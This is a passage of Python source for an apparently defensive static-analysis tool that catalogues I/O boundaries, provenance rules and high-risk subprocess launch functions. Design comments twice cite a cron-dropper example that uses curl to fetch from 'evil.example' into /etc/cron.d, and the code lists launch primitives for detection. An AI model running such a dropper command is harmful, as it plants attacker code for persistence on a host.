# SPDX-License-Identifier: AGPL-3.0-or-later
"""I/O boundary analysis — catalogue, matching, tagging and map (ADR-0016).

Provides a per-language catalog of I/O primitive functions/methods, each
classified by boundary type. The closed set of catalog-declarable boundary
tags is ``CATALOG_BOUNDARY_TYPES`` below (fs_read/fs_write, net_send/net_recv,
ipc_recv/ipc_send, env_read/host_info_read/env_write, subprocess,
db_read/db_write, navigation_read,
process_send, logging, browser_storage_read/browser_storage_write,
``net_listen``, ``db_compose``, ``ipc_listen`` and ``command_line_read``); the synthesized
``external_potential`` and disclosed ``command_launch`` complete
``KNOWN_IO_BOUNDARIES``. ``net_listen``, ``db_compose`` and ``ipc_listen`` sit
on the ADR-0049 **deferred-crossing** axis: the call does not itself cross a
boundary, it arranges for a later one, so each is disclosed rather than
counted in the headline and shadows its data boundary (``net_recv`` /
``db_read`` / ``ipc_recv``; ``DEFERRED_CROSSING_SHADOWS``). Catalogs are YAML
files in the ``io_primitives/`` directory alongside this module.

Beyond the catalogue itself, this module owns the whole ADR-0016 pipeline:

- **Overlays.** ``load_overlay_catalog`` loads a project-local overlay file
  (which omits ``status``, WI-sihiz) and ``load_catalog`` merges its
  rows, so a repository can declare the I/O of its own third-party
  dependencies; the shipped catalogue stays stdlib-scoped. Separately,
  community overlays SHIPPED in ``io_primitives_overlays/`` load BY DEFAULT
  (ADR-0047; ``default_overlays``, ``load_catalog(include_defaults=True)``,
  off via ``--no-default-overlays``) beneath any project-local ones. Their rows
  are stamped ``IoPrimitive.unvouched``: they can add a detection but never
  count as examined for a clean verdict, never replace a row that already
  holds the same qualified name (``load_catalog``; the run counts the rows
  not applied, ``community_rows_not_applied``), and a shipped default may not declare
  ``module_completeness`` (``validate_default_overlays``). The stamp follows the
  FILE's ``provenance: community`` line wherever the file sits (ADR-0061,
  ``overlay_declares_community``), so a copy seeded into the user's
  io_primitives.d stays unvouched and its completeness grants are withheld
  until the line is deleted. An overlay that does not parse or repeats a key
  is refused as ``IoPrimitiveOverlayError`` (a ``CatalogueError``, exit 2) by
  the load and by the provenance pre-read alike (``_read_overlay_yaml``); one
  that is not a mapping, or carries a boundary section or row of the wrong
  type, is refused under the same type by the load (``load_overlay_catalog``),
  while the pre-read reads it as not community.
- **Mode discrimination.** A primitive can be rowed at more than one mode, so
  a write stops classifying as a read, and a single primitive can name more
  than one boundary at once.
- **Opacity.** ``OPAQUE_BOUNDARIES`` / ``PRODUCER_OPAQUE_BOUNDARIES`` name the
  boundaries whose downstream effect the analysis cannot see (a launched
  program's own I/O), which is what ``command_launch`` discloses rather than
  resolves. ``HIGH_RISK_PRIMITIVES`` is a display-only marker scoped to
  ``subprocess`` launches.
- **The boundary map.** ``compute_boundary_map`` assembles the wire artifact
  versioned by ``IO_BOUNDARIES_SCHEMA_VERSION``, with ``compute_leaf_rollups``
  aggregating chains per leaf and ``_compute_external_potential`` synthesizing
  the disclosed-only external-potential bucket when node data is supplied (the
  CLI hides its per-call listing from text output unless
  ``--show-external-potential``).
- **Untraced calls are I/O unknown, not no I/O (WI-pogar, ADR-0016 §7).** An
  ``external_potential`` chain is a call into a named module whose source was
  not analysed -- installed dependency source is not parsed by default -- and
  that no row classifies. Each chain carries ``dst_ecosystem``, the ADR-0041
  §3 stamp already on the boundary node (``module_ecosystem`` is its one
  predicate, shared with ``commands.supply_chain_summary._make_ecosystem_classifier``), and
  ``untraced_modules`` groups the modules by it: ``third_party`` is an
  untraced dependency, ``stdlib`` a runtime module the catalogue has not
  enumerated, ``unknown`` a language whose standard library is not enumerated
  (every language but Python today), where hypergumbo cannot tell the two
  apart and does not guess. A fourth group, ``first_party``, takes the
  modules ``is_first_party_module`` calls the repository's own, whatever
  their stamp, so an unresolved call into the repository's own package is
  not listed as a dependency. A slot naming several modules (a C / C++
  ``#include`` set) is listed one module per disjunct the catalogue has not
  enumerated. These chains keep the ``external_potential``
  boundary; what they add is their cause, and a text view that does not hide
  them under "No I/O boundary calls detected."
- **One row-choice rule.** ``named_lookup_arm`` is how BOTH ``lookup_with_module``
  and taint's ``_lookup_named_entry`` decide which row a named call reaches
  (INV-foda): an exact qualified-name hit first, then the module slot filtering
  the short-name rows (an empty result is a refusal), then ``gate_named_entry``
  when there is no usable slot. ``prefer_exact_owner`` narrows the survivors to
  rows whose module IS the slot, so a receiver call on ``requests.Session`` is
  not credited to the package function ``requests.get`` (INV-vusum). A c/cpp
  slot lists the headers the file can see, its own ``#include`` lines and
  what in-repo headers include transitively (``include_closure``); two or
  more are stored once as a ``module-set-`` handle (``module_sets``).
  ``module_hint_disjuncts`` expands the handle and splits the list per header
  (INV-funuf) and, in c/cpp only, maps a C++ C-library
  header to its C stem through ``_CXX_C_LIBRARY_HEADERS`` (``<cstdio>`` reaches
  the ``stdio`` rows, WI-hilot). The c/cpp analyzers ask
  ``declared_by_an_included_header`` through the same rule (WI-rimon), so a
  call to a primitive an included header declares is not captured by a
  same-named definition in another file (a platform shim) and stays catalogued.
- **One catalogue per call.** ``catalog_for_call`` answers which catalogue
  speaks for a call: the callee's language, redirected for FFI (a cgo
  ``go:C:`` call is the C catalogue's, with no module hint). The tagger, the
  ``external_potential`` bucket and verify-claims' starvation proxy
  (``method_starved_modules``) all ask it, so a call cannot vanish from one
  view while another, keyed on a different language, still reports it.
- **First-party detection.** ``is_definitionally_first_party`` answers, from
  each language's resolution rules in ``FIRST_PARTY_MODULE_GRAMMARS`` (Rust's
  ``crate``/``super``/``self``; relative specifiers in JS/TS, Python, and quoted
  C/C++/ObjC includes), whether a module
  reference names this repository. A relative specifier counts
  only when it lands on source the analysis read: one through ``node_modules``
  / ``vendor``, or one climbing above the analysed root, stays reported
  (INV-juvul). An unknown language suppresses nothing. It is one of the
  three tests ``is_first_party_module`` combines, with ``is_analyzed_module``
  (the module names source this analysis read) and
  ``is_first_party_package`` (a name the repository's manifests publish).
  That one predicate lets ``verify-claims``' coverage gate stop reporting
  the module as an unexamined dependency and files it under
  ``untraced_modules["first_party"]`` in io-boundaries, so the two views
  never disagree about which modules are the repository's own.
- **Catalogue status and the closed-world gate.** ``_validate_catalog_dict``
  checks a catalogue's ``status`` at load: ``provenance_declared`` requires an
  https ``stdlib_provenance.source_url`` on a host in
  ``ALLOWED_PROVENANCE_HOSTNAME_SUFFIXES``, ``in_progress`` requires nothing,
  and the retired ``complete`` is refused (INV-titih). A language with no
  catalogue loads as ``CATALOG_STATUS_UNSUPPORTED``, and
  ``in_progress_languages`` names the languages whose results must be
  disclosed as possibly incomplete. Coverage is claimed per module in
  ``module_completeness``; ``module_io_is_enumerated`` matches a module
  exactly against it, never a child module, and also accepts a slot naming
  a type defined at a granted owner when that grant's ``types_read:`` key
  records that the owner's types were read (``module_types_read``; the
  owner comes from ``type_owner_of``, ADR-0016 §7). It is the one predicate
  that may treat silence as an examined negative. verify-claims' gate and
  the ``external_potential`` synthesis ask it through
  ``unenumerated_disjuncts``, the one rule for a slot that could name
  several modules: ALL of them must be enumerated, not ANY, so one
  enumerated header cannot vouch for a file that also includes unenumerated
  ones. The synthesis drops a call whose every module is enumerated (as it
  drops a ``stdlib_other`` symbol).
- **Row annotations**, each validated at load because each fails silently:
  ``abstains_to`` names the row an unstamped call falls back to (INV-fatok);
  ``requires_target_kind`` drops a row unless every collapsed site's
  ``io_target_kind`` resolves to it, with no fallback (WI-dorus, for
  ``java.io.PrintStream``); ``requires_argument_count`` drops a row unless
  some collapsed site states one of the listed numbers of arguments (``new
  Date()`` reads the clock, ``new Date(ms)`` does not); ``boundary_ruling`` records why a primitive carries
  several boundaries, and ``multi_boundary_reason`` is the one predicate that
  combines it with mode discrimination and ``simultaneous`` (INV-vaduk).
  ``returns_handle`` marks an inbound row whose call hands back a handle rather
  than the data it read, so taint does not taint the return value (WI-patit;
  refused on a non-boolean or a non-inbound row). The ``resource_naming`` map feeds ``suppresses_resource_naming_finding``, which
  lets taint mark a finding resource-naming-only only when the row is
  classified, naming is not itself the danger, and ``content_args`` is
  explicitly ``[]``. Every catalogue and overlay is parsed by
  ``load_yaml_strict``, which raises ``DuplicateYamlKeyError`` instead of
  PyYAML's silent last-wins (INV-nular), and ``kind_assertion_census`` counts
  the name-to-boundary assertions a run rests on, how many carry a written
  rationale, and the community-overlay ones apart.

How It Works
------------
1. ``load_catalog(language, overlay_paths=None, *, include_defaults=True)``
   reads the YAML for the given language, merges any parent catalog, the
   shipped default overlays and any project-local overlay, and returns an
   ``IoBoundaryCatalog`` with a flat list of ``IoPrimitive`` entries plus
   O(1) lookup by qualified name.
2. ``classify_call_in_catalog(...)`` is the production matcher: it resolves a
   call edge against the catalog via ``lookup_with_module``, applying
   module-hint filtering, FFI redirection, ``io_mode`` discrimination
   (across every collapsed call site — INV-vukiv), ``io_target_kind``
   discrimination from the call site's own stamp (so a write whose target
   is a pipe rather than a file selects the right row or none), the call
   owner's external ancestors when finalize stamped them (a call on an in-repo
   type that does not define the member reaches its library parent's row:
   ``App.Repo.all`` -> ``Ecto.Repo``; ``owner_ancestry``), a retry with
   the module qualifier stripped when the name slot re-states it, and a
   short-name fallback that :func:`short_name_fallback_withheld` withholds
   when the destination is a first-party callable or the unresolved stub was
   superseded by a resolved in-repo edge. A write that only discards (an
   in-memory or null-device target) still matches its row here; it is
   ``tag_io_boundaries`` that declines to tag it, because the catalogue did
   examine the call. (``match_edge_to_primitive`` is a bare name-only lookup with no
   production caller — it exists for tests and ad-hoc probing. Do not reach
   for it expecting the tagger's behaviour.)
3. The boundary-tagging pass, ``tag_io_boundaries`` (ADR-0016 Phase 1b),
   uses those matches to stamp ``io_boundary``
   and ``io_primitive`` onto edges in the graph, ``io_unvouched`` when the
   row is a community row hypergumbo does not vouch for (serialized as ``IoChain.unvouched``:
   still a detection, but verify-claims counts the call as unexamined),
   plus ``io_boundaries``
   (plural) when more than one boundary is true of the edge: a primitive
   that crosses several at once, collapsed call sites that span read and
   write, or a producer opacity stamp kept beside the catalogue row.
4. ``compute_boundary_map`` runs the tagger itself, then walks the tagged
   graph back to each reachable caller, producing the chains the ``io-boundaries`` command prints and
   ``verify-claims`` adjudicates.

Why YAML Catalogs
-----------------
The set of stdlib I/O functions per language is finite and stable — it
changes only with major language releases. Externalising the list to YAML
keeps the analysis logic independent of any single language, reuses the
pattern established by ADR-0015 dataflow YAML, and makes it easy to
add new languages or community-contributed corrections.
"""
from __future__ import annotations

import posixpath
import urllib.parse
from collections.abc import Set as AbstractSet
from dataclasses import dataclass, field, replace
from functools import lru_cache
from pathlib import Path
from typing import (
    TYPE_CHECKING, Any, Final, Iterable, Mapping, NamedTuple, Optional, Sequence,
)

import yaml

from . import kept_work
from .arbitration import is_superseded_stub
from .axis_meta_keys import write_meta_key
from .candidates import every_site_tied
from .construction import construction_calls
from .edge_types import is_grpc_rpc_implementation
from .io_primitive_kinds import (
    YAML_SECTIONS,
    called_on_a_named_owner,
    kind_for_yaml_section,
    reached_through_an_instance,
    read_not_called,
)
from .io_boundary_types import (
    DIRECTION_INBOUND,
    all_io_boundary_names,
    catalog_declarable_names,
    disclosed_only_names,
    find_io_boundary,
    opacity_names,
)
from .call_constructs import first_site_match
from .ir import NodeId, symbol_name_slot, symbol_path_slot
from .member_names import MEMBER_NAME_SEPARATORS
from .module_sets import expand_module_slot
from .owner_ancestry import ancestor_retry_hints
from .paths import HEADER_SUFFIXES
from .yaml_catalogs import (
    PROVENANCE_COMMUNITY,
    CatalogueError,
    declares_community,
    parse_yaml_once,
    refuse_unknown_provenance,
    reject_unknown_keys,
    unquoted_if_community,
    COMMUNITY_TEXT_WITHHELD,
    text_declares_community,
)

if TYPE_CHECKING:
    from .ir import Edge, ExternalRef


# ---------------------------------------------------------------------------
# io-boundaries --json envelope schema version
# ---------------------------------------------------------------------------
# The ``io-boundaries`` JSON envelope is a *separate* wire contract from
# the behavior-map envelope (which has its own ``schema_version`` value
# starting at 0.1.0, emitted by the ``commands`` modules at the run/sketch/slice
# sites). This constant versions the top-level envelope shape produced
# by :meth:`BoundaryMap.to_dict` (and by the filtered-output path in
# ``cmd_io_boundaries``).
#
# Top-level envelope keys:
#   - schema_version: str (this constant)
#   - total_io_edges: int
#   - external_potential_edges / command_launch_edges / net_listen_edges /
#     db_compose_edges / ipc_listen_edges: int  (disclosed-only bucket counts)
#   - boundaries: dict[str, BoundaryMapEntry.to_dict()]
#   - untraced_modules: dict[str, list[str]]  (WI-pogar: the modules behind
#     the ``external_potential`` chains, grouped by ``dst_ecosystem``)
#   - unsupported_languages: list[str]  (added by ``cmd_io_boundaries``)
#
# Bumping rules:
#   - Adding a new top-level key: minor bump (1.0 -> 1.1).
#   - Renaming or removing a key, or changing a value type: major bump
#     (1.0 -> 2.0).
#   - Changes to ``BoundaryMapEntry.to_dict()`` / ``IoChain.to_dict()``
#     shape are part of this same contract — they share the version.
IO_BOUNDARIES_SCHEMA_VERSION: str = "2.6"  # Fields by version: 2.6 IoChain.unvouched + untraced_modules.first_party (WI-tobit); 2.5 ipc_listen_edges (WI-gaziv); 2.4 untraced_modules + IoChain.dst_ecosystem (WI-pogar); 2.3 db_compose_edges (WI-fasap); 2.2 net_listen_edges (WI-nosah); 2.1 command_launch_edges (WI-javoh); 2.0 total_io_edges excludes disclosed-only buckets + external_potential_edges (WI-huhit/WI-foduh).


# ---------------------------------------------------------------------------
# Canonical I/O boundary vocabulary
# ---------------------------------------------------------------------------
# ``CATALOG_BOUNDARY_TYPES`` is the closed set of boundary tags that an
# io-primitives catalog YAML may declare: ``IoBoundaryCatalog._from_dict`` iterates
# exactly these keys, and refuses any top-level key outside ``_CATALOGUE_KEYS``
# (WI-hapon).
# ``compute_boundary_map`` additionally synthesizes one boundary that no
# catalog declares — ``external_potential`` — for unmatched first-party
# call edges (see ``_compute_external_potential``).
#
# ``KNOWN_IO_BOUNDARIES`` is therefore the complete universe of names that
# can ever appear as a ``BoundaryMap.entries`` key. ``verify_claims`` uses
# it to validate a claim's ``constraint.boundary`` at load time so an
# unknown/typo'd boundary errors instead of silently confirming a
# ``must_not_exist`` claim against a boundary the analyzer never produces
# (INV-gobob / WI-ruzib). Validating against this canonical set — not
# against the keys present in a *given* map — is deliberate: a repo that
# legitimately has zero ``net_send`` chains must still accept a
# ``must_not_exist: net_send`` claim and confirm it.
#
# Why ``browser_storage_*`` is its own boundary, and why its read side is not
# an auto-derived taint source: see its specs in ``io_boundary_types.py``
# (WI-lokuv / WI-kanir-huzuj).

#: The status of a catalogue that DOES NOT EXIST (WI-gofah). Not one of the two
#: values a catalogue file may declare about itself — ``_validate_catalog_dict``
#: refuses it in a YAML — because it describes the absence of the file rather
#: than anything the file says. Set only on ``load_catalog``'s missing-file
#: fallback, whose companion signal is ``is_supported=False`` (INV-javam).
CATALOG_STATUS_UNSUPPORTED: str = "unsupported"

# DERIVED FROM THE REGISTRY (ADR-0050), not written out here. Each spec
# declares whether a catalogue may declare it; ``catalog_declarable_names``
# returns those IN DECLARATION ORDER, because ``IoBoundaryCatalog._from_dict`` iterates this
# tuple and several sites resolve a primitive declared under two boundaries by
# first-declared-wins. A property test pins the order, not just the membership.
CATALOG_BOUNDARY_TYPES: tuple[str, ...] = catalog_declarable_names()
KNOWN_IO_BOUNDARIES: frozenset[str] = all_io_boundary_names()

# Boundaries that are DISCLOSED but EXCLUDED from the ``total_io_edges``
# headline (the verified/curated I/O surface). ``external_potential`` is
# unclassified calls into NAMED external modules, potential and unverified I/O
# (WI-huhit/WI-foduh; receiver-unresolved placeholders are skipped, INV-toguh);
# ``command_launch``
# is the high-volume, definite-but-uncurated command-mediated launch cohort
# (WI-javoh). Both are surfaced in their own ``BoundaryMap`` count fields so a
# consumer sees them without them inflating the headline.
# DERIVED: a spec's ``counts_in_headline=False``. Headline membership cuts
# ACROSS the axis partition -- ``subprocess`` is opaque AND curated, so it
# counts -- which is why it is per-value metadata on the spec rather than an
# axis query with one special case (ADR-0024 fold-residue discipline).
_DISCLOSED_ONLY_BOUNDARIES: frozenset[str] = disclosed_only_names()


# The DEFERRED-CROSSING boundaries, mapped to the data boundary each one makes
# unexaminable (ADR-0049 ruling 2). THIS IS NOT ``OPAQUE_BOUNDARIES``, and the
# difference is the whole design.
#
# ``subprocess`` opacity is TOTAL: control left the process for a program that
# could do anything, so a launch site makes EVERY boundary unexaminable and
# ``compute_boundary_coverage`` withholds a clean verdict for all of them.
# A deferred crossing is the opposite shape -- we know EXACTLY what we cannot
# see. ``net/http.ListenAndServe`` means inbound network data will arrive
# somewhere this call does not name; it says nothing whatever about whether the
# program writes files. Putting it in ``OPAQUE_BOUNDARIES`` would send every
# server in every language to ``inconclusive`` on ``fs_write``, ``env_read`` and
# the rest -- a change that REPORTS LESS, on a gate that already withholds, so
# a test that only checks that verdicts are withheld cannot catch it.
#
# So the shadow is SCOPED: a ``net_listen`` site blocks a clean ``net_recv``
# verdict and nothing else. ADR-0049 ruling 2 clause 3 says exactly this ("over
# the CORRESPONDING data boundary"); the scoping is the ruling, not an
# optimisation of it.
#
# WHY THE SHADOW IS REQUIRED AT ALL, rather than the tag simply minting nothing.
# A call the catalogue CLASSIFIED is what ``examined`` means (INV-buzab).
# Retagging a launch call to a boundary that mints no taint still classifies it,
# so without the shadow the call counts as an examined negative and
# ``verify-claims`` returns a green tick over live ingress. The outbound
# direction has the same hazard: cataloguing ``curl`` as ``net_send`` turns a
# cron-dropper claim from ``inconclusive`` (rc 4) into ``confirmed`` (rc 0)
# (ADR-0016).
# A disclosure boundary without its shadow is a false-all-clear generator and is
# strictly worse than leaving the false source in place.
DEFERRED_CROSSING_SHADOWS: dict[str, str] = {
    "net_listen": "net_recv",
    # A composed-but-unevaluated query. The python analyzer emits the
    # in-scope evaluation (``for``, index, ``list()``) as its own ``db_read``
    # call site, so what the shadow discloses is the OTHER case -- a QuerySet
    # handed to a scope this call does not name, whose read no call site
    # represents (WI-fasap).
    "db_compose": "db_read",
    # A Unix-domain listener. Its data arrives from another local process, so
    # the corresponding data boundary is ipc_recv, by medium (WI-gaziv).
    "ipc_listen": "ipc_recv",
}

# Boundaries whose classification records that the analysis CANNOT SEE PAST the
# call, rather than a known and complete I/O surface (INV-gahuz).
#
# THE DISTINCTION THIS DRAWS, and why it is a property of the vocabulary rather
# than of any one consumer. Every other boundary names something the catalogue
# KNOWS a primitive does: ``os.makedirs`` is an ``fs_write`` and that is the
# whole of its I/O, so a call to it is an examined negative for a network claim.
# A ``subprocess`` row asserts the opposite — that control leaves this process
# for a program whose behaviour is not in the edge set at all. Both are correct
# classifications; only one of them licenses "I looked and found nothing".
#
# WHY ``subprocess`` IS THE ONLY MEMBER, and this is a closed question rather
# than an oversight. ``IoBoundaryCatalog._from_dict`` iterates exactly
# ``CATALOG_BOUNDARY_TYPES``, so a catalog can never declare anything outside
# it; ``external_potential`` and ``command_launch`` are synthesised, never
# declared, and already excluded from the verified surface by
# ``_DISCLOSED_ONLY_BOUNDARIES`` above. ``subprocess`` is therefore the single
# catalog-declarable boundary that means opacity. If a future boundary is added
# to ``CATALOG_BOUNDARY_TYPES`` whose meaning is "control left this process",
# it belongs here too, and the axis-conformance tests are what will ask.
#
# WHAT GOES WRONG WITHOUT IT: a program whose only statement is
# ``subprocess.run(["curl", "-o", "/etc/cron.d/pwned", "https://evil.example/p"])``
# would return ``confirmed`` rc 0 for BOTH a ``fs_write`` and a ``net_send``
# ``must_not_exist`` claim, while ``open(f, "w")`` and ``socket.send``
# controls return ``violated`` rc 1.
OPAQUE_BOUNDARIES: frozenset[str] = opacity_names(catalog_declarable=True)

# The SAME question — "did control leave this process?" — asked of the other
# channel (INV-larol). A boundary here is SYNTHESISED BY A PRODUCER rather than
# declared by a catalogue, so ``declares_opaque_crossing`` can never see it: the
# bash analyzer stamps ``meta.io_boundary = "command_launch"`` directly on an
# external-command edge (bash.py, WI-javoh) because no catalogue describes
# external commands: ``io_primitives/bash.yaml`` (INV-vavup) catalogues only
# the shell's own surface (redirection, environment and host-info expansions)
# and models no command rows, and per ADR-0016's implementation note it is not
# going to — cataloguing ``curl`` as ``net_send`` would attribute curl's
# network activity to the shell script, and no clean invariant separates
# ``curl`` from ``git``.
#
# DISJOINT FROM ``OPAQUE_BOUNDARIES`` BY CONSTRUCTION, and the split is the
# point rather than an accident of naming. A catalog-declarable boundary is
# inert unless it is in ``CATALOG_BOUNDARY_TYPES``; a producer-stamped one is
# inert if it IS, because ``IoBoundaryCatalog._from_dict`` iterates exactly that tuple and
# the catalogue channel would then be the one carrying it. Each set is
# reachable through exactly one channel, and a test asserts each direction —
# collapsing them into a single set makes one half unreachable whichever way it
# is spelled.
#
# WHAT KEEPS IT SHUT. ``io_primitives/bash.yaml`` ships (redirection,
# environment and host-info rows, no command rows), so bash edges reach the
# catalogue; command launches stay opaque because verify_claims asks the
# producer stamp FIRST (``_is_producer_stamped_launch``, asked by
# ``_opaque_launch_sites`` and by ``_adjudicate_external_modules``, the
# coverage gate's walk), even when a catalogue row would also classify the
# call. The order matters: for a script whose only command is
# ``curl -o /etc/cron.d/pwned <url>`` and the claim "never writes to the host
# filesystem", a ``curl -> net_send`` catalogue row asked first would return
# ``confirmed`` rc 0 — a green tick over a write into a root cron directory —
# where the stamp-first order withholds the verdict.
PRODUCER_OPAQUE_BOUNDARIES: frozenset[str] = opacity_names(catalog_declarable=False)


# ---------------------------------------------------------------------------
# Provenance allowlist
# ---------------------------------------------------------------------------
# Hostnames that are permitted as the host of a catalog's
# ``stdlib_provenance.source_url``.  Match is suffix-based, so
# ``docs.python.org`` matches the ``python.org`` suffix.  This defends
# against typos and unofficial sources: a catalog declaring
# ``status: provenance_declared`` with provenance pointing at, say,
# ``stackoverflow.com`` is rejected at load time.
#
# Adding to this list is a governance change — additions go through PR
# review with justification (same shape as ``ALLOWED_WEBSITES.md``).
# Each entry must be the official documentation host of a programming
# language's stdlib (or a closely-related authority such as MDN for
# browser globals, cppreference.com for C/C++, GNU for libc).

ALLOWED_PROVENANCE_HOSTNAME_SUFFIXES: frozenset[str] = frozenset({
    # Python
    "python.org",
    # Go
    "golang.org", "go.dev", "pkg.go.dev",
    # Rust
    "rust-lang.org",
    # JavaScript / Node / browsers
    "nodejs.org", "developer.mozilla.org",
    # Java / JVM ecosystem
    "oracle.com", "openjdk.org",
    # C# / .NET
    "microsoft.com", "dotnet.microsoft.com",
    # Apple platforms (Swift, Objective-C)
    "apple.com", "developer.apple.com", "swift.org",
    # JVM offshoots
    "kotlinlang.org", "scala-lang.org",
    # BEAM
    "elixir-lang.org", "hexdocs.pm", "erlang.org",
    # Functional family
    "haskell.org", "ocaml.org", "clojure.org",
    # Other major languages
    "ruby-lang.org", "dart.dev", "php.net", "perl.org",
    "crystal-lang.org", "nim-lang.org", "ziglang.org",
    "julialang.org", "racket-lang.org", "tcl-lang.org",
    "lua.org", "r-project.org",
    # C / C++ / POSIX
    "cppreference.com", "gnu.org", "man7.org",
    "openbsd.org", "freebsd.org", "netbsd.org",
    "opengroup.org",
    # Standards bodies (ISO C, ISO C++, RFCs)
    "iso.org", "ietf.org",
})


def _validate_catalog_dict(
    language: str, status: str, provenance: Optional[dict[str, Any]],
) -> None:
    """Validate a catalog dict against the provenance governance rules.

    For ``status: provenance_declared``, ``stdlib_provenance`` MUST be
    present and its ``source_url`` MUST be an HTTPS URL whose hostname
    suffix-matches an entry in
    :data:`ALLOWED_PROVENANCE_HOSTNAME_SUFFIXES`.  For
    ``status: in_progress``, no provenance is required.

    The value names exactly what is checked: a citation, not coverage
    (INV-titih). Coverage is claimed per module in ``module_completeness``
    (dated per-module audits), so the retired ``status: complete`` — a word
    that asserts coverage over a check of the citation alone — is REFUSED
    rather than silently accepted, and this validator never acquires a
    row-counting duty the value does not name.

    Raises ``ValueError`` on any violation.  Called from
    :meth:`IoBoundaryCatalog._from_dict` so violations surface at load
    time, not at edge-matching time.
    """
    if status == "complete":
        raise ValueError(
            f"Catalog for {language!r} declares status='complete', which "
            f"asserted a coverage claim nothing ever checked. "
            f"Use 'provenance_declared' — validated as exactly a citation "
            f"check (https URL on an allowlisted documentation host). "
            f"Per-module coverage is claimed via module_completeness.",
        )
    if status not in ("provenance_declared", "in_progress"):
        raise ValueError(
            f"Catalog for {language!r} has invalid status {status!r}; "
            f"expected 'provenance_declared' or 'in_progress'.",
        )
    if status != "provenance_declared":
        return
    if not provenance or not provenance.get("source_url"):
        raise ValueError(
            f"Catalog for {language!r} has status='provenance_declared' "
            f"but no stdlib_provenance.source_url. Either declare a "
            f"provenance URL or set status to 'in_progress'.",
        )
    url = provenance["source_url"]
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme != "https":
        raise ValueError(
            f"Catalog for {language!r} has stdlib_provenance.source_url "
            f"{url!r} — must use https scheme.",
        )
    hostname = parsed.hostname or ""
    matched = any(
        hostname == suffix or hostname.endswith("." + suffix)
        for suffix in ALLOWED_PROVENANCE_HOSTNAME_SUFFIXES
    )
    if not matched:
        raise ValueError(
            f"Catalog for {language!r} has stdlib_provenance.source_url "
            f"{url!r} whose hostname {hostname!r} does not suffix-match "
            f"the allowlist (ALLOWED_PROVENANCE_HOSTNAME_SUFFIXES). Add "
            f"the hostname suffix to the allowlist if it is the official "
            f"documentation source for the language's stdlib.",
        )


# ---------------------------------------------------------------------------
# High-risk primitives (subprocess-scoped display refinement)
# ---------------------------------------------------------------------------
#
# ``high_risk`` is a DISPLAY-ONLY triage marker on the ``io-boundaries``
# output (the CLI ``*** HIGH RISK ***`` markers + the ``high_risk`` /
# ``has_high_risk`` JSON keys). It has NO verify-claims / taint / slice
# consumer, so a wrong classification is an audit-UX false negative, not a
# soundness bug.
#
# It is deliberately SCOPED TO ``subprocess``: launching an external program
# is arbitrary code execution, the one boundary with a clean "always risky"
# invariant (ratcheted by ``TestHighRiskPrimitivesDriftGuard``). It is NOT a
# net/fs risk taxonomy. The canonical, ADR-backed risk model for I/O
# boundaries is the taint source/sink model in ``taint.py``
# (``AUTO_SINK_ZONE_MAP`` / ``AUTO_SOURCE_LABEL_MAP``; ADR-0017 §2b; spec
# §"Taint sinks/sources") — write-side/egress boundaries are untrusted
# sinks, read-side sensitive boundaries are untrusted sources — and that is
# what verify-claims actually consumes. Destructive-filesystem and
# network-egress risk are carried there (network risk additionally at the
# chain ``dst_tier`` level), NOT curated here (WI-gitad, WI-sugav, WI-jihuj):
# a hand-maintained net/fs ``high_risk`` set would duplicate the taint
# taxonomy, disagree with it on ``fs_write`` (taint: every write is a sink;
# ``high_risk``: only destructive writes), and could never be principled.
HIGH_RISK_PRIMITIVES: frozenset[str] = frozenset({
    # Subprocess / code execution — Python. Every boundary=subprocess
    # entry in every catalogue must appear here or in
    # HIGH_RISK_EXEMPTIONS_SUBPROCESS (TestHighRiskPrimitivesDriftGuard).
    "subprocess.Popen", "subprocess.run", "subprocess.call",
    "subprocess.check_call", "subprocess.check_output",
    "os.system", "os.popen", "os.execv", "os.execve", "os.execvp",
    "os.execvpe", "os.execl", "os.execle", "os.execlp", "os.execlpe",
    "os.fork", "os.forkpty",
    "os.spawnl", "os.spawnle", "os.spawnlp", "os.spawnlpe",
    "os.spawnv", "os.spawnve", "os.spawnvp", "os.spawnvpe",
    # The launch conveniences and spawn family, plus asyncio's subprocess
    # pair. A launch row elsewhere in a module does not vouch for these
    # (INV-zubuh's one-boundary-vouches-for-all shape).
    "subprocess.getoutput", "subprocess.getstatusoutput",
    "os.posix_spawn", "os.posix_spawnp", "os.startfile",
    "asyncio.create_subprocess_exec", "asyncio.create_subprocess_shell",
    # multiprocessing launches its workers -- a fork or a spawn(Popen) per
    # Process.start(), and Pool() starts a set at once (WI-dupok).
    "multiprocessing.Process.start", "multiprocessing.Pool",
    # The same launches at the names scip-python labels them with: where
    # typeshed declares them (WI-zufis; python.yaml rows them as twins).
    "asyncio.subprocess.create_subprocess_exec",
    "asyncio.subprocess.create_subprocess_shell",
    "multiprocessing.process.BaseProcess.start",
    # help() pages through pydoc.pipepager, which is
    # subprocess.Popen(shell=True) over the environment's pager on a tty.
    # A launch is a launch; the invariant above admits no "but it is only
    # less" carve-out (INV-bofab).
    "builtins.help",
    # platform.architecture() runs `file -b <executable>`, and
    # platform.processor() / platform.platform() run `uname -p`. Same rule
    # (INV-bosus).
    "platform.architecture", "platform.processor", "platform.platform",
    # Go
    "os/exec.Command", "os/exec.CommandContext",
    "os/exec.Cmd.CombinedOutput", "os/exec.Cmd.Output",
    "os/exec.Cmd.Run", "os/exec.Cmd.Start",
    "golang.org/x/sys/execabs.Command", "golang.org/x/sys/execabs.CommandContext",
    "syscall.Exec", "syscall.ForkExec",
    # Java / Kotlin / Scala (JVM ProcessBuilder is shared)
    "java.lang.ProcessBuilder.start", "java.lang.Runtime.exec",
    "java.lang.ProcessBuilder.command",
    "scala.sys.process.Process.apply", "scala.sys.process.Process.run",
    # `Process(cmd)`: the companion sugar, under the name the analyzer emits (WI-narij).
    "scala.sys.process.Process.Process",
    "scala.sys.process.ProcessBuilder.run",
    "scala.sys.process.ProcessBuilder.lineStream",
    "scala.sys.process.ProcessBuilder.lazyLines",
    # Rust
    "std::process::Command.spawn", "std::process::Command.output",
    "std::process::Command.status", "std::process::Command.new",
    # JavaScript / Node
    "child_process.exec", "child_process.execSync",
    "child_process.spawn", "child_process.spawnSync",
    "child_process.execFile", "child_process.execFileSync",
    "child_process.fork",
    # C / C++
    "unistd.exec", "unistd.execl", "unistd.fork",
    "stdlib.system", "stdlib.popen",
    "unistd.execle", "unistd.execlp", "unistd.execv",
    "unistd.execve", "unistd.execvp",
    "spawn.posix_spawn", "spawn.posix_spawnp",
    # Elixir
    "System.cmd", "System.shell",
    "Port.command", "Port.open",
    # Erlang — the BEAM shell-out and the port primitive it is built on
    # (WI-jupaf). Elixir's `System.cmd` above does not cover them.
